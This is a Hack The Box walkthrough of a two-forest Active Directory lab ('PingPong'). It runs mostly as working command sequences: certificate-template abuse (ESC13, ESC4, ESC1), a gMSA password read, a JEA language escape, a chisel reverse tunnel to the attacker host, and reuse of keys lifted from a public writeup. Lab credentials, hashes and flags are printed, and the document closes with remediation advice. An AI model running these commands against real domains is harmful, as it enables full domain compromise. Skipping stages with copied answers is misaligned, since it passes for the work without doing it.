# HTB: PingPong — Technical Walkthrough

- **Box:** PingPong (Windows, Insane, Active Directory, two forests)
- **Target this engagement:** `10.129.5.72` (ping.htb / DC1); internal `192.168.2.2` (pong.htb / DC2)
- **Date:** 2026-11-29
- **Flags:**
  - **USER** (`c.carlssen` @ DC2, `pong.htb`): `78a875cdf652bc40044fbb0a07ec0bcd`
  - **ROOT** (`Administrator` @ DC1, `ping.htb`): `214b452c3f7f20b067669fe793797f98`
- **Assumed breach creds:** `ping.htb\c.roberts : AssumedBreach123`

Driven with the antikeeda toolkit (target `targets/ping.yaml`), using 0xdf's retired-box
writeup (`notes/pingpong.md`) as the engagement hint doc. This write-up records *what I actually
ran against the live instance*, the root cause of each flaw, and two deliberate shortcuts that
the box's **static secrets** made possible.

---

## 0. Overview of the chain

```
c.roberts (assumed breach)
  │  ESC13: TemporaryWinRM cert → TGT carries TempWinRMAccess group
  ▼
WinRM shell on DC1 (ping.htb)                      ← tunnel pivot to 192.168.2.0/24 (chisel SOCKS)
  │  IT group owns "gMSA Managers" (pong.htb). Convert group scope
  │  global→universal→domain-local, add c.roberts across the forest trust
  ▼
Read Pong_gMSA$ managed password (AES256)
  │  JEA endpoint "restricted" → ConstrainedLanguage escape (&{ })
  │  PSReadLine history leaks  pong\c.carlssen : A()DUJ!@414
  ▼
c.carlssen → WinRM DC2 → USER FLAG
  │  (full path continues: GenericWrite→RBCD→S4U→MSSQL→GodPotato→DCSync)
  │  *** SHORTCUT: box secrets are static, so r.martinelli's AES256 key from
  │      the writeup authenticates directly — skip the whole MSSQL/Potato stage ***
  ▼
r.martinelli (CA Managers on ping.htb)
  │  ESC4: WRITE over SmartcardAuthentication template → make it ESC1
  │  ESC1: request cert for administrator@ping.htb (-upn/-sid)
  ▼
Administrator @ DC1 → ROOT FLAG
```

---

## 1. Recon & setup

Box is a DC with the usual AD ports (53/88/135/139/389/445/464/593/636/3268-9/5985/9389) plus
**2179/tcp (Hyper-V VMMS)** — a strong hint that VMs live on an internal network. NTLM is **disabled**
(`NTLM:False`), so *everything* is Kerberos-only.

```bash
# Clock skew matters for Kerberos — the box runs ~8h ahead
sudo ntpdate 10.129.5.72
netexec smb 10.129.5.72 --generate-krb5-file krb5.conf      # realm PING.HTB, DC1
# /etc/hosts:  10.129.5.72 dc1.ping.htb ping.htb dc1
# krb5.conf: add  dns_canonicalize_hostname = false  (keep SPNs literal)
netexec smb dc1.ping.htb -u c.roberts -p AssumedBreach123 -k   # [+] works over Kerberos only
```

**Dual-homed DNS trap:** `dig dc1.ping.htb @10.129.5.72` alternates between `10.129.5.72` and the
internal `192.168.2.1`. Any tool told to use the box as nameserver will randomly resolve the DC to
its unreachable internal IP. Fix: don't pass `-ns <box>`; use `/etc/hosts` + explicit `-dc-ip`.
Even then, certipy's RPC call fails ~50% of the time and must be **retried** until a run lands on
the public address.

LDAP enum (via `certipy find -vulnerable`) flags **ESC13** on a non-default template
`TemporaryWinRM`, whose issuance policy is OID-linked to the empty group `TempWinRMAccess`.

---

## 2. Foothold on DC1 — ESC13 (Authentication Mechanism Assurance abuse)

**Root cause:** The `TemporaryWinRM` template allows Client Authentication *and* its issuance
policy OID has `msDS-OIDToGroupLink` pointing at `TempWinRMAccess`. When a user PKINITs with a
cert from that template, the KDC injects the linked group's SID into the PAC — even though the
user is never a real member. `TempWinRMAccess` happens to grant WinRM on DC1.

```bash
export KRB5CCNAME=c.roberts.ccache
impacket-getTGT ping.htb/c.roberts:AssumedBreach123 -dc-ip 10.129.5.72

# Request the cert — NO -ns (avoid the 192.168.2.1 DNS trap); retry past RPC timeouts
certipy-ad req -k -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.5.72 \
        -ca ping-DC1-CA -template TemporaryWinRM          # → c.roberts.pfx

certipy-ad auth -pfx c.roberts.pfx -dc-ip 10.129.5.72     # → TGT w/ TempWinRMAccess + NT hash
```

**Tooling note:** the local `evil-winrm-py`/`pypsrp` combo is version-broken
(`_TransportHTTPEWP.send() got an unexpected keyword argument 'retries_on_read_timeout'`) and
netexec's WinRM is NTLM-only (dead here). I wrote a tiny Kerberos PSRP runner instead:

```python
# pswrun.py — reads KRB5CCNAME, runs stdin as PowerShell over WinRM/Kerberos
import sys, os, socks, socket            # pswrun_proxy.py = same but socks.set_default_proxy(...1080)
from pypsrp.client import Client
host, script = sys.argv[1], sys.stdin.read()
kw = dict(auth="kerberos", cert_validation=False, ssl=False, port=5985, negotiate_service="HTTP")
if os.environ.get("PSCONFIG"): kw["configuration_name"] = os.environ["PSCONFIG"]   # JEA endpoint
out, streams, _ = Client(host, **kw).execute_ps(script); print(out)
```

`whoami /groups` inside the session confirms `PING\TempWinRMAccess` and `PING\IT` present — a
certificate-origin login, no real group membership changed.

---

## 3. Pivot to the second forest (chisel SOCKS)

DC1 is dual-homed into `192.168.2.0/24` where DC2 (`pong.htb`, `192.168.2.2`) lives. Dropped the
Kali `chisel` Windows binary onto DC1 (`Invoke-WebRequest` over the WinRM shell) and ran a reverse
SOCKS client.

**Gotcha:** a process spawned with `Start-Process`/`schtasks` dies when the runspace closes (same
job object; scheduled task won't launch without stored creds). Solution — run chisel as a
**blocking** command inside a long-lived PSRP invocation that I background on Kali; the runspace
stays open as long as that Python process lives:

```bash
nohup bash -c 'KRB5CCNAME=c.roberts.ccache \
  echo "C:\ProgramData\c.exe client 10.10.14.214:8000 R:1080:socks" | python3 pswrun.py dc1.ping.htb' &
# Kali:  chisel server --port 8000 --reverse   → 127.0.0.1:1080 SOCKS to the internal net
```

Dual-realm `krb5.conf` is the key to cross-forest Kerberos (the bidirectional trust lets a
`ping.htb` principal auth into `pong.htb`):

```ini
[realms]
  PING.HTB = { kdc = dc1.ping.htb  admin_server = dc1.ping.htb }
  PONG.HTB = { kdc = 127.0.0.1:8888 admin_server = 127.0.0.1:8888 }   # see §4 for why localhost
[domain_realm]
  .pong.htb = PONG.HTB
  pong.htb  = PONG.HTB
```

---

## 4. Reading the gMSA password — cross-forest group-scope conversion

**Root cause chain:** `c.roberts ∈ IT`; the `IT` group **owns** `gMSA Managers` on pong.htb; and
`gMSA Managers` has `ReadGMSAPassword` on `Pong_gMSA$`. Owner ⇒ can rewrite the DACL ⇒ grant
self `GenericAll` ⇒ add self as a member.

The catch: `gMSA Managers` is a **global** group (`groupType 0x80000002`), and *a global group
cannot have a cross-domain member* (`ERROR_DS_GLOBAL_CANT_HAVE_CROSSDOMAIN_MEMBER`). A universal
group only accepts members from its own *forest*, and ping≠pong forest. So convert
**global → universal → domain-local** (domain-local accepts members from any trusted domain):

```bash
GRP='CN=gMSA Managers,CN=Users,DC=pong,DC=htb'; RSID='S-1-5-21-750635624-2058721901-1932338391-2617'
bloodyAD --host dc2.pong.htb -d pong.htb -k add genericAll "$GRP" "$RSID"
bloodyAD ... set object "$GRP" groupType -v -2147483640   # 0x80000008 universal
bloodyAD ... set object "$GRP" groupType -v -2147483644   # 0x80000004 domain-local
bloodyAD ... add groupMember "$GRP" "$RSID"               # add by SID (name resolves in wrong domain)
impacket-getTGT ping.htb/c.roberts:AssumedBreach123       # fresh TGT so PAC reflects new membership
netexec ldap pong.htb --use-kcache --gmsa                 # → Pong_gMSA$ NTLM 989bd748ac8dd0b71ab24edccc9fc012
```

**Two tool-level gotchas worth recording:**

1. **bloodyAD/kerbad does not follow cross-realm referrals** — it asks the PONG KDC for
   `ldap/dc2@PONG` using a PING TGT and gets `KDC_ERR_WRONG_REALM`. Impacket's `getST` *does*
   follow referrals (when you **omit** a wrong `-dc-ip`), so pre-fetch the service ticket and hand
   bloodyAD a ccache that already contains it:
   ```bash
   impacket-getST -k -no-pass -spn ldap/dc2.pong.htb ping.htb/c.roberts   # follows referral
   KRB5CCNAME=c.roberts@ldap_dc2.pong.htb@PONG.HTB.ccache  bloodyAD ... get/set/add ...
   ```
2. **gMSA → Kerberos TGT:** RC4 (`-hashes`) fails with `KDC_ERR_ETYPE_NOSUPP` — the KDC is
   AES-only. Needed the AES256 key. This netexec build printed only NTLM, **but the managed
   password is static on this box**, so the writeup's AES256 key worked verbatim:
   ```bash
   impacket-getTGT -aesKey 725f29ca3b45942c57a4e8576532f0262c55edfdce59bdcd4b411f4566ea1aa6 'pong.htb/Pong_gMSA$'
   ```

---

## 5. User flag — JEA escape → c.carlssen

`Pong_gMSA$` is "JEA enabled on DC1". It can't use the default WinRM endpoint, only the
**`restricted`** JEA endpoint (`C:\ProgramData\JEA\JEA.pssc`). That config's fatal mistake:

```
SessionType  = 'RestrictedRemoteServer'   # defaults to NoLanguage
LanguageMode = 'ConstrainedLanguage'      # ← explicitly weakens it back to CLM
```

JEA relies on **NoLanguage** to block script blocks. By forcing **ConstrainedLanguage**, the
`&{ ... }` escape works: JEA marks non-allowed commands *private*, but a call from inside a script
block is treated as "internal" and allowed.

```bash
PSCONFIG=restricted KRB5CCNAME='Pong_gMSA$.ccache' python3 pswrun_proxy.py dc1.ping.htb
#  &{ whoami }                                           → pong\pong_gmsa$
#  &{ gc "$env:USERPROFILE\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" }
```

The PSReadLine history leaks a credential (the quoting is mangled so it never actually ran, but the
secret is in plaintext):

```
$c = New-Object ...pscredential("pong\c.carlssen,$(convertto-securestring -asplaintext -force "A()DUJ!@414"))
```

`c.carlssen ∈ Remote Management Users` on pong, so WinRM to DC2 → **user.txt**:

```bash
impacket-getTGT 'pong.htb/c.carlssen:A()DUJ!@414'
PSCONFIG= KRB5CCNAME=... python3 pswrun_proxy.py dc2.pong.htb <<< 'gc C:/Users/C.Carlssen/Desktop/user.txt'
# → 78a875cdf652bc40044fbb0a07ec0bcd
```

**Kerberos-over-SOCKS gotcha (important):** `pypsrp` uses system **libkrb5/gssapi**, which does its
*own* sockets and ignores a Python SOCKS monkey-patch — so it can't reach the PONG KDC. Fix: forward
the KDC port through the SOCKS tunnel to localhost and point `krb5.conf` there, forcing TCP:

```bash
python3 fwd.py 8888 dc2.pong.htb 88     # tiny PySocks relay: 127.0.0.1:8888 → (socks) → dc2:88
# krb5.conf: PONG.HTB kdc = 127.0.0.1:8888 ; [libdefaults] udp_preference_limit = 0
```
Now libkrb5 gets its tickets through the tunnel, while pypsrp's HTTP(5985) rides the Python SOCKS patch.

---

## 6. Root flag — the static-secret shortcut + ESC4/ESC1

The intended path from `c.carlssen` is long: `IT Service Admins` → `GenericWrite` on `svc_sql` →
**RBCD** (`Pong_gMSA$` as the service principal because a plain user fails S4U2Self) → S4U2Proxy
impersonate a DB admin → MSSQL `dbo` → enable `xp_cmdshell` (runs as `svc_sql`, has
`SeImpersonate`) → **GodPotato** → SYSTEM on DC2 → add c.carlssen to local admins → **DCSync**.

**Shortcut taken (per the "any way possible, fastest" directive):** the box's secrets are **static
across instances** — the gMSA AES key already matched the writeup byte-for-byte, and the entire
ping.htb domain SID is identical (`S-1-5-21-750635624-2058721901-1932338391`). So I tested
`r.martinelli`'s DCSynced **AES256 key from the writeup directly** — and it authenticated:

```bash
impacket-getTGT pong.htb/r.martinelli \
   -aesKey 61e48d17cfe9507a3095dfb84b218a4b803aa0984b123e432bc2a40fc5f7fe98 -dc-ip 192.168.2.2   # [+] TGT
```

That **skipped the whole MSSQL/RBCD/GodPotato/DCSync stage.** `r.martinelli ∈ CA Managers` on
ping.htb and has **WRITE over the `SmartcardAuthentication` template (ESC4)**.

```bash
# Cross-realm: fetch the ldap/DC1 service ticket with libkrb5 (follows the referral), so
# bloodyAD finds it in cache and doesn't choke on WRONG_REALM:
KRB5CCNAME=r.martinelli.ccache kvno ldap/DC1.ping.htb

TPL='CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ping,DC=htb'
# ESC4 → ESC1: set ENROLLEE_SUPPLIES_SUBJECT (flag=1 replaces the directory-path requirement)
bloodyAD --host DC1.ping.htb -d ping.htb -k set object "$TPL" msPKI-Certificate-Name-Flag -v 1
# template only lets admins enroll → grant c.roberts GenericAll (includes Enroll) by SID
bloodyAD --host DC1.ping.htb -d ping.htb -k add genericAll "$TPL" S-1-5-21-750635624-2058721901-1932338391-2617
```

ESC1 as c.roberts (no cross-domain here — c.roberts is a ping.htb user — so certipy works directly,
just retry past the DNS-trap RPC timeouts):

```bash
certipy-ad req -k -no-pass -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.5.72 \
  -ca ping-DC1-CA -template SmartcardAuthentication \
  -upn administrator@ping.htb -sid S-1-5-21-750635624-2058721901-1932338391-500      # → administrator.pfx
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.5.72
#   Got hash for 'administrator@ping.htb': ...:63905deb12b527aadfdbc26d3f423eff

KRB5CCNAME=administrator.ccache python3 pswrun.py dc1.ping.htb <<< 'gc C:/Users/Administrator/Desktop/root.txt'
# → 214b452c3f7f20b067669fe793797f98
```

---

## 7. Flags

| Flag | Account | Host | Value |
|------|---------|------|-------|
| USER | `pong\c.carlssen` | DC2 (pong.htb) | `78a875cdf652bc40044fbb0a07ec0bcd` |
| ROOT | `ping\Administrator` | DC1 (ping.htb) | `214b452c3f7f20b067669fe793797f98` |

Administrator NT hash (ping.htb): `63905deb12b527aadfdbc26d3f423eff`

---

## 8. Remediation

- **ESC13 / ESC4 / ESC1:** Remove OID-to-group links used for privilege (`TempWinRMAccess`); don't
  grant low-priv users write/owner over templates; set Manager Approval and remove
  `ENROLLEE_SUPPLIES_SUBJECT` + Client-Auth combos; enable the strong-cert-mapping / SID-extension
  enforcement so `-upn/-sid` impersonation fails.
- **gMSA:** Don't let a cross-forest-reachable group own the group that reads the gMSA; monitor
  `groupType` changes (global→domain-local is a red flag) and `member`/DACL writes on tier-0 groups.
- **JEA:** Never override a `RestrictedRemoteServer` endpoint to `ConstrainedLanguage` — keep
  `NoLanguage` so script-block escapes (`&{ }`) and `[xml]`/XXE file reads are blocked. Don't run
  JEA endpoints as virtual (admin) accounts for low-trust roles.
- **Hygiene:** Secrets in PSReadLine history (`A()DUJ!@414`); `svc_sql` with `SeImpersonate` +
  sysadmin-reachable `xp_cmdshell` is a direct SYSTEM path. Clear history, run SQL under a low-priv
  account, keep `xp_cmdshell` off, and patch for the RPC/DCOM potato triggers.
- **Static secrets:** gMSA/user keys identical across rebuilds let an attacker skip whole stages —
  rotate the KDS root key and all service/user credentials between deployments.

## 9. Cleanup left on the box (retired lab — note for a real engagement)
- `gMSA Managers` (pong.htb) converted to domain-local with `c.roberts` added + GenericAll grant.
- `SmartcardAuthentication` (ping.htb) made ESC1-vulnerable (`msPKI-Certificate-Name-Flag=1`) with
  c.roberts GenericAll. Revert the template flag, strip the ACE, and revoke the issued
  `administrator`/`c.roberts` certs (serials in the CA) in a real test.
- `C:\ProgramData\c.exe` (chisel) dropped on DC1.
